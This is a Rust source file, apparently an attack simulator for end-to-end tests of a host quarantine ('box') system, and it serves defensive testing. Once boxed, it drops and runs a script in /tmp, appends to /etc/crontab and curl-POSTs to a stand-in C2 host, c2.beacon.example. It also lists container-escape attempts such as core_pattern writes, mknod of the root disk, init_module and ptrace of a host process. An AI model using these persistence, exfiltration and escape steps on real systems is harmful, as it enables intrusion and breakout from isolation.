// SPDX-License-Identifier: MIT OR Apache-2.0
//! The box modes (v0.4 design §6). Each gets its tree quarantined the
//! way a box takes it: run from /tmp (25), a `memfd_create` (20) and a
//! loopback scan (40), never an exec of a memfd, which the helper
//! refuses. Then it waits to find itself in a box and does its steps
//! there. "In a box" is an overlay root under a cgroup namespace rooted
//! at the process's scope, which a container with its own cgroup
//! namespace looks like too: run these only on an e2e host, never in a
//! container.
//!
//! The memfd it makes is its report: one line per step, written there
//! because anything it wrote to a file would be one more change in the
//! box, and stdout leads to a stand-in that discards it. A check reads
//! it through `/proc/<pid>/fd` of the copy. Every network target is a
//! documentation range or a name under `.example`.

use std::ffi::CString;
use std::fs::{File, OpenOptions};
use std::io::Write;
use std::os::fd::{AsRawFd, FromRawFd};
use std::os::unix::fs::OpenOptionsExt;
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use crate::beacon::{in_incident_scope, root_fs, OVERLAYFS_MAGIC};

/// The report memfd's name, as `/proc/<pid>/fd` shows it.
pub const REPORT: &str = "aegis-sim-report";
/// How long to wait to be boxed: quarantine, the dump and the restore,
/// which an emulated host takes minutes over.
const WAIT: Duration = Duration::from_secs(300);
/// What write-then-beacon writes in the box.
const DROPPER: &str = "/tmp/aegis-sim-dropper";
const CRONTAB: &str = "/etc/crontab";
const C2: &str = "c2.beacon.example";
/// Threads the `threads` mode runs.
pub const THREADS: usize = 16;

/// A mode's report memfd, one line per step.
struct Before {
    report: File,
}

impl Before {
    fn line(&mut self, l: &str) {
        let _ = self.report.write_all(format!("{l}\n").as_bytes());
    }

    fn step(&mut self, step: &str, target: &str, r: Result<String, String>) -> bool {
        let ok = r.is_ok();
        self.line(&match r {
            Ok(d) => format!("{step} {target}: ok {d}"),
            Err(e) => format!("{step} {target}: refused {e}"),
        });
        ok
    }
}

fn err(e: impl std::fmt::Display) -> String {
    e.to_string()
}

fn last_err() -> String {
    std::io::Error::last_os_error().to_string()
}

/// The report memfd, which is also the 20 that, with the scan's 40 and
/// /tmp's 25, quarantines the tree.
fn report() -> Result<File, String> {
    let name = CString::new(REPORT).unwrap();
    // SAFETY: a valid C string; memfd_create returns an fd or -1.
    let fd = unsafe { libc::memfd_create(name.as_ptr(), libc::MFD_CLOEXEC) };
    if fd < 0 {
        return Err(format!("memfd_create: {}", last_err()));
    }
    // SAFETY: a fresh fd nothing else owns.
    Ok(unsafe { File::from_raw_fd(fd) })
}

/// Scores the rest of the 85 and waits to be boxed.
fn quarantine_then_box(b: &mut Before) -> Result<(), i32> {
    if crate::linux::port_scan("127.0.0.0/8") != 0 {
        return Err(1);
    }
    let until = Instant::now() + WAIT;
    while !boxed() {
        if Instant::now() >= until {
            b.line("box: never boxed; no step run");
            return Err(1);
        }
        std::thread::sleep(Duration::from_millis(250));
    }
    b.line("box: running in a box");
    Ok(())
}

/// Whether this process runs in a box: an overlay root under a cgroup
/// namespace whose root is its scope. Quarantined but not yet boxed
/// (held in -q) doesn't count: nothing may be written there.
fn boxed() -> bool {
    let cg = std::fs::read_to_string("/proc/self/cgroup").unwrap_or_default();
    let fs = root_fs();
    fs == OVERLAYFS_MAGIC && in_incident_scope(&cg, fs)
}

fn start(stay: u64) -> Result<(Before, Instant), i32> {
    let end = Instant::now() + Duration::from_secs(stay);
    match report() {
        Ok(report) => Ok((Before { report }, end)),
        Err(e) => {
            eprintln!("aegis-sim: {e}");
            Err(1)
        }
    }
}

fn stay_until(end: Instant) {
    std::thread::sleep(end.saturating_duration_since(Instant::now()));
}

/// A file opened before the quarantine, appended to after it.
fn open_append(path: &str) -> Result<File, String> {
    OpenOptions::new()
        .append(true)
        .open(path)
        .map_err(|e| format!("{path}: {e}"))
}

/// A shared, writable mapping of the first page of `path`, made before
/// the quarantine. It must be at least a page long.
struct Mapped {
    at: *mut u8,
    len: usize,
}

// SAFETY: the mapping lives as long as the process and is only written
// at distinct offsets.
unsafe impl Send for Mapped {}
unsafe impl Sync for Mapped {}

fn map_shared(path: &str) -> Result<Mapped, String> {
    let f = OpenOptions::new()
        .read(true)
        .write(true)
        .open(path)
        .map_err(|e| format!("{path}: {e}"))?;
    let len = 4096;
    // SAFETY: a fresh shared mapping of an open file; checked below.
    let at = unsafe {
        libc::mmap(
            std::ptr::null_mut(),
            len,
            libc::PROT_READ | libc::PROT_WRITE,
            libc::MAP_SHARED,
            f.as_raw_fd(),
            0,
        )
    };
    if at == libc::MAP_FAILED {
        return Err(format!("mmap {path}: {}", last_err()));
    }
    // The mapping keeps the file; the descriptor isn't needed.
    Ok(Mapped { at: at.cast(), len })
}

impl Mapped {
    fn put(&self, off: usize, bytes: &[u8]) {
        assert!(off + bytes.len() <= self.len);
        // SAFETY: inside the mapping, which is writable and shared.
        unsafe { std::ptr::copy_nonoverlapping(bytes.as_ptr(), self.at.add(off), bytes.len()) };
    }

    fn sync(&self) -> Result<(), String> {
        // SAFETY: the whole mapping, made above.
        match unsafe { libc::msync(self.at.cast(), self.len, libc::MS_SYNC) } {
            0 => Ok(()),
            _ => Err(format!("msync: {}", last_err())),
        }
    }
}

/// §1's story. Before the quarantine it opens `preopened` to append and
/// maps `mapped`; once boxed it drops and runs a payload in /tmp,
/// appends to /etc/crontab, appends through the old descriptor, writes
/// through the old mapping, looks up a name, posts over HTTPS with
/// verification on, and scans the box's own loopback, so a boxed
/// connect lands on the incident's timeline.
pub fn write_then_beacon(stay: u64, preopened: &str, mapped: &str) -> i32 {
    let (mut b, end) = match start(stay) {
        Ok(x) => x,
        Err(c) => return c,
    };
    let (mut old, map) = match (open_append(preopened), map_shared(mapped)) {
        (Ok(f), Ok(m)) => (f, m),
        (Err(e), _) | (_, Err(e)) => {
            eprintln!("aegis-sim: {e}");
            return 1;
        }
    };
    if let Err(c) = quarantine_then_box(&mut b) {
        return c;
    }
    b.step("dropper", DROPPER, dropper());
    b.step(
        "crontab",
        CRONTAB,
        open_append(CRONTAB).and_then(|mut f| {
            f.write_all(b"# aegis-sim was here\n")
                .map(|()| "appended".into())
                .map_err(err)
        }),
    );
    b.step(
        "preopened",
        preopened,
        old.write_all(b"appended from the box\n")
            .map(|()| "appended".into())
            .map_err(err),
    );
    map.put(0, b"BOXED");
    b.step(
        "mapped",
        mapped,
        map.sync().map(|()| "wrote 5 bytes".into()),
    );
    b.step("dns", C2, resolve(C2));
    let url = format!("https://{C2}/upload");
    b.step("https-post", &url, curl_post(&url));
    b.step("scan", "127.0.0.1", loopback_scan());
    b.line("done");
    stay_until(end);
    0
}

/// A script in /tmp, run: what a dropper leaves.
fn dropper() -> Result<String, String> {
    OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o755)
        .open(DROPPER)
        .and_then(|mut f| f.write_all(b"#!/bin/sh\nexit 0\n"))
        .map_err(err)?;
    let st = Command::new(DROPPER)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .map_err(err)?;
    if st.success() {
        Ok("ran".into())
    } else {
        Err(format!("exited {st}"))
    }
}

fn resolve(name: &str) -> Result<String, String> {
    use std::net::ToSocketAddrs;
    (name, 443)
        .to_socket_addrs()
        .map_err(err)?
        .find(std::net::SocketAddr::is_ipv4)
        .map(|a| a.ip().to_string())
        .ok_or_else(|| "no IPv4 address".into())
}

/// A POST with certificate verification on, as a payload exfiltrating
/// would. Exit 0 or 23 (writing the response failed) means it was sent.
fn curl_post(url: &str) -> Result<String, String> {
    let st = Command::new("/usr/bin/curl")
        .args([
            "-sS",
            "-m",
            "10",
            "-o",
            "/dev/null",
            "--data",
            "k=aegis-sim",
            url,
        ])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .map_err(err)?;
    match st.code() {
        Some(c @ (0 | 23)) => Ok(format!("(curl exit {c})")),
        c => Err(format!(
            "(curl exit {})",
            c.map_or("signal".into(), |c| c.to_string())
        )),
    }
}

/// Twelve connects to closed ports on the box's own loopback: past the
/// scan detector's ten failed connects, and nowhere a packet can leave.
fn loopback_scan() -> Result<String, String> {
    use std::net::{SocketAddr, TcpStream};
    let refused = (9000u16..9012)
        .filter(|&p| {
            let a = SocketAddr::from(([127, 0, 0, 1], p));
            TcpStream::connect_timeout(&a, Duration::from_millis(500)).is_err()
        })
        .count();
    Ok(format!("{refused} of 12 refused"))
}

/// A pre-opened descriptor, a shared mapping and `THREADS` threads.
/// Once boxed, every thread appends its own line through the old
/// descriptor and writes its own byte into the mapping. With `fill`,
/// the main thread then writes `fill` until the box's image is full.
pub fn threads(stay: u64, preopened: &str, mapped: &str, fill: Option<&str>) -> i32 {
    let (mut b, end) = match start(stay) {
        Ok(x) => x,
        Err(c) => return c,
    };
    let (old, map) = match (open_append(preopened), map_shared(mapped)) {
        (Ok(f), Ok(m)) => (Arc::new(f), Arc::new(m)),
        (Err(e), _) | (_, Err(e)) => {
            eprintln!("aegis-sim: {e}");
            return 1;
        }
    };
    let go = Arc::new(AtomicBool::new(false));
    let wrote = Arc::new(AtomicUsize::new(0));
    let handles: Vec<_> = (0..THREADS)
        .map(|i| {
            let (go, wrote, old, map) = (go.clone(), wrote.clone(), old.clone(), map.clone());
            std::thread::spawn(move || {
                while !go.load(Ordering::Acquire) {
                    std::thread::sleep(Duration::from_millis(100));
                }
                map.put(i, &[b'a' + i as u8]);
                if (&*old)
                    .write_all(format!("thread {i}\n").as_bytes())
                    .is_ok()
                {
                    wrote.fetch_add(1, Ordering::AcqRel);
                }
            })
        })
        .collect();
    // Never boxed: the writers stay parked, so nothing reaches the
    // host's files before the process exits.
    if let Err(c) = quarantine_then_box(&mut b) {
        return c;
    }
    let tasks = std::fs::read_dir("/proc/self/task").map_or(0, Iterator::count);
    b.line(&format!("tasks {tasks}"));
    go.store(true, Ordering::Release);
    for h in handles {
        let _ = h.join();
    }
    let n = wrote.load(Ordering::Acquire);
    b.step(
        "threads",
        &THREADS.to_string(),
        if n == THREADS {
            Ok(format!("{n} wrote"))
        } else {
            Err(format!("{n} wrote"))
        },
    );
    b.step(
        "mapped",
        mapped,
        map.sync().map(|()| format!("{THREADS} bytes")),
    );
    if let Some(path) = fill {
        b.step("fill", path, fill_up(path));
    }
    b.line("done");
    stay_until(end);
    0
}

/// Writes `path` a MiB at a time, synced as it goes so the box's memory
/// holds little of it, until a write fails. Refused (as a step) with the
/// error and how far it got; ok only if it never filled, which is wrong.
fn fill_up(path: &str) -> Result<String, String> {
    let mut f = OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)
        .map_err(err)?;
    let chunk = vec![0x5au8; 1 << 20];
    for mib in 0..4096u32 {
        if let Err(e) = f.write_all(&chunk).and_then(|()| f.sync_data()) {
            return Err(format!("{e} after {mib} MiB"));
        }
    }
    Ok("4096 MiB and never full".into())
}

/// Each way out of the box in §6, one line each: `refused:` or
/// `ESCAPED:`. Exits 1 on any escape. `host_pid` is a process outside
/// the box to signal and trace. The root disk's device number is read
/// before the quarantine, on the host.
pub fn escape(stay: u64, host_pid: i32) -> i32 {
    let (mut b, end) = match start(stay) {
        Ok(x) => x,
        Err(c) => return c,
    };
    // SAFETY: stat fills a struct we own, through a NUL-terminated path.
    let root_dev = unsafe {
        let mut st: libc::stat = std::mem::zeroed();
        if libc::stat(c"/".as_ptr(), &mut st) != 0 {
            eprintln!("aegis-sim: stat /: {}", last_err());
            return 1;
        }
        st.st_dev
    };
    if let Err(c) = quarantine_then_box(&mut b) {
        return c;
    }
    let mut escaped = 0;
    for (name, strict, r) in attempts(root_dev, host_pid) {
        let line = match r {
            Ok(how) => {
                escaped += 1;
                format!("ESCAPED: {name}: {how}")
            }
            Err(e) if strict && !matches!(e.raw_os_error(), Some(libc::EPERM | libc::EACCES)) => {
                escaped += 1;
                format!("ESCAPED: {name}: past the permission check: {e}")
            }
            Err(e) => format!("refused: {name}: {e}"),
        };
        b.line(&line);
    }
    b.line("done");
    stay_until(end);
    i32::from(escaped > 0)
}

type Attempt = (&'static str, bool, Result<String, std::io::Error>);

/// Each attempt: its name, whether only EPERM or EACCES counts as
/// refused (the call itself reached the permission check), and what it
/// did.
fn attempts(root_dev: libc::dev_t, host_pid: i32) -> Vec<Attempt> {
    let io = std::io::Error::last_os_error;
    let rc = |r: libc::c_long, ok: &str| {
        if r < 0 {
            Err(io())
        } else {
            Ok(ok.to_string())
        }
    };
    let mut out: Vec<Attempt> = Vec::new();
    // SAFETY, for every call below: plain syscalls with valid, NUL-
    // terminated strings and structs we own; every fd made is closed.
    unsafe {
        out.push((
            "mount a tmpfs",
            true,
            rc(
                libc::mount(
                    c"aegis-sim".as_ptr(),
                    c"/tmp".as_ptr(),
                    c"tmpfs".as_ptr(),
                    0,
                    std::ptr::null(),
                )
                .into(),
                "mounted on /tmp",
            ),
        ));
        out.push((
            "remount /proc/sys read-write",
            true,
            rc(
                libc::mount(
                    std::ptr::null(),
                    c"/proc/sys".as_ptr(),
                    std::ptr::null(),
                    libc::MS_REMOUNT | libc::MS_BIND,
                    std::ptr::null(),
                )
                .into(),
                "remounted",
            ),
        ));
        out.push((
            "write core_pattern",
            false,
            OpenOptions::new()
                .write(true)
                .open("/proc/sys/kernel/core_pattern")
                .and_then(|mut f| f.write_all(b"|/tmp/aegis-sim-core"))
                .map(|()| "written".into()),
        ));
        let disk = c"/tmp/aegis-sim-disk";
        out.push((
            "mknod and open the root disk",
            true,
            match libc::mknod(disk.as_ptr(), libc::S_IFBLK | 0o600, root_dev) {
                0 => {
                    let fd = libc::open(disk.as_ptr(), libc::O_RDONLY);
                    libc::unlink(disk.as_ptr());
                    if fd < 0 {
                        // Made but not opened: still a device node made.
                        Ok("made the node, open refused".into())
                    } else {
                        libc::close(fd);
                        Ok("opened".into())
                    }
                }
                _ => Err(io()),
            },
        ));
        out.push((
            "open /dev/kvm",
            false,
            match libc::open(c"/dev/kvm".as_ptr(), libc::O_RDWR) {
                fd if fd >= 0 => {
                    libc::close(fd);
                    Ok("opened".into())
                }
                _ => Err(io()),
            },
        ));
        out.push((
            "mknod /dev/kvm",
            true,
            rc(
                libc::mknod(
                    c"/tmp/aegis-sim-kvm".as_ptr(),
                    libc::S_IFCHR | 0o600,
                    libc::makedev(10, 232),
                )
                .into(),
                "made",
            ),
        ));
        libc::unlink(c"/tmp/aegis-sim-kvm".as_ptr());
    }
    for (name, path) in [
        ("connect to the system D-Bus", "/run/dbus/system_bus_socket"),
        (
            "connect to systemd's private socket",
            "/run/systemd/private",
        ),
    ] {
        out.push((
            name,
            false,
            std::os::unix::net::UnixStream::connect(path).map(|_| "connected".into()),
        ));
    }
    // SAFETY: as above.
    unsafe {
        let mut now: libc::timespec = std::mem::zeroed();
        libc::clock_gettime(libc::CLOCK_REALTIME, &mut now);
        out.push((
            "settimeofday",
            true,
            rc(
                libc::clock_settime(libc::CLOCK_REALTIME, &now).into(),
                "set",
            ),
        ));
        // BPF_MAP_CREATE of a one-entry array.
        let mut attr = [0u32; 32];
        attr[0] = 2;
        attr[1] = 4;
        attr[2] = 4;
        attr[3] = 1;
        let fd = libc::syscall(
            libc::SYS_bpf,
            0,
            attr.as_mut_ptr(),
            std::mem::size_of_val(&attr),
        );
        if fd >= 0 {
            libc::close(fd as i32);
        }
        out.push(("bpf()", true, rc(fd, "made a map")));
        let image = [0u8; 64];
        out.push((
            "init_module",
            true,
            rc(
                libc::syscall(
                    libc::SYS_init_module,
                    image.as_ptr(),
                    image.len(),
                    c"".as_ptr(),
                ),
                "loaded",
            ),
        ));
        out.push((
            "kill a host pid",
            false,
            rc(libc::kill(host_pid, 0).into(), "signalled"),
        ));
        let r = libc::ptrace(libc::PTRACE_SEIZE, host_pid, 0, 0);
        if r == 0 {
            libc::ptrace(libc::PTRACE_DETACH, host_pid, 0, 0);
        }
        out.push(("ptrace a host pid", false, rc(r, "attached")));
    }
    out.push((
        "write a cgroup file",
        false,
        OpenOptions::new()
            .write(true)
            .open("/sys/fs/cgroup/cgroup.procs")
            .and_then(|mut f| f.write_all(std::process::id().to_string().as_bytes()))
            .map(|()| "written".into()),
    ));
    // SAFETY: as above; this process is single-threaded, as unshare of a
    // user namespace needs.
    unsafe {
        out.push((
            "unshare a user namespace",
            true,
            rc(libc::unshare(libc::CLONE_NEWUSER).into(), "unshared"),
        ));
        let fd = libc::socket(libc::AF_NETLINK, libc::SOCK_RAW, libc::NETLINK_ROUTE);
        if fd >= 0 {
            libc::close(fd);
        }
        out.push(("a netlink socket", false, rc(fd.into(), "made")));
        out.push(("an address change by ioctl", true, set_lo_addr()));
    }
    out
}

/// SIOCSIFADDR on lo, to 10.255.255.1.
unsafe fn set_lo_addr() -> Result<String, std::io::Error> {
    let s = libc::socket(libc::AF_INET, libc::SOCK_DGRAM, 0);
    if s < 0 {
        return Err(std::io::Error::last_os_error());
    }
    let mut ifr: libc::ifreq = std::mem::zeroed();
    for (d, c) in ifr.ifr_name.iter_mut().zip(b"lo") {
        *d = *c as libc::c_char;
    }
    let sin = (&raw mut ifr.ifr_ifru).cast::<libc::sockaddr_in>();
    (*sin).sin_family = libc::AF_INET as libc::sa_family_t;
    (*sin).sin_addr.s_addr = u32::from_be_bytes([10, 255, 255, 1]).to_be();
    let r = libc::ioctl(s, libc::SIOCSIFADDR as _, &ifr);
    let e = std::io::Error::last_os_error();
    libc::close(s);
    if r == 0 {
        Ok("changed".into())
    } else {
        Err(e)
    }
}

/// A tree the box refuses, then quarantined: one holding an io_uring,
/// which criu can't move, or with `child`, one with that command running
/// as a child (in a confined domain, say). The helper refuses it at its
/// check and it stays at the floor.
pub fn unboxable(stay: u64, child: &[String]) -> i32 {
    let (mut b, end) = match start(stay) {
        Ok(x) => x,
        Err(c) => return c,
    };
    if let [cmd, args @ ..] = child {
        // Started, and given time to exec, before anything scores: a
        // frozen tree forks nothing.
        if let Err(e) = Command::new(cmd).args(args).spawn() {
            eprintln!("aegis-sim: running {cmd}: {e}");
            return 1;
        }
        std::thread::sleep(Duration::from_secs(1));
        b.line(&format!("child {cmd}"));
    } else {
        let mut params = [0u32; 30];
        // SAFETY: io_uring_setup with a zeroed params struct (120 bytes)
        // we own; the fd is kept open on purpose.
        let ring = unsafe { libc::syscall(libc::SYS_io_uring_setup, 4, params.as_mut_ptr()) };
        if ring < 0 {
            eprintln!("aegis-sim: io_uring_setup: {}", last_err());
            return 1;
        }
        b.line(&format!("io_uring fd {ring}"));
    }
    if crate::linux::port_scan("127.0.0.0/8") != 0 {
        return 1;
    }
    stay_until(end);
    0
}

#[cfg(test)]
#[test]
fn a_step_line_says_ok_or_refused() {
    let mut b = Before {
        report: report().unwrap(),
    };
    assert!(b.step("dns", C2, Ok("198.18.0.1".into())));
    assert!(!b.step("https-post", "x", Err("(curl exit 6)".into())));
    let text = std::fs::read_to_string(format!("/proc/self/fd/{}", b.report.as_raw_fd())).unwrap();
    assert_eq!(
        text,
        "dns c2.beacon.example: ok 198.18.0.1\nhttps-post x: refused (curl exit 6)\n"
    );
}
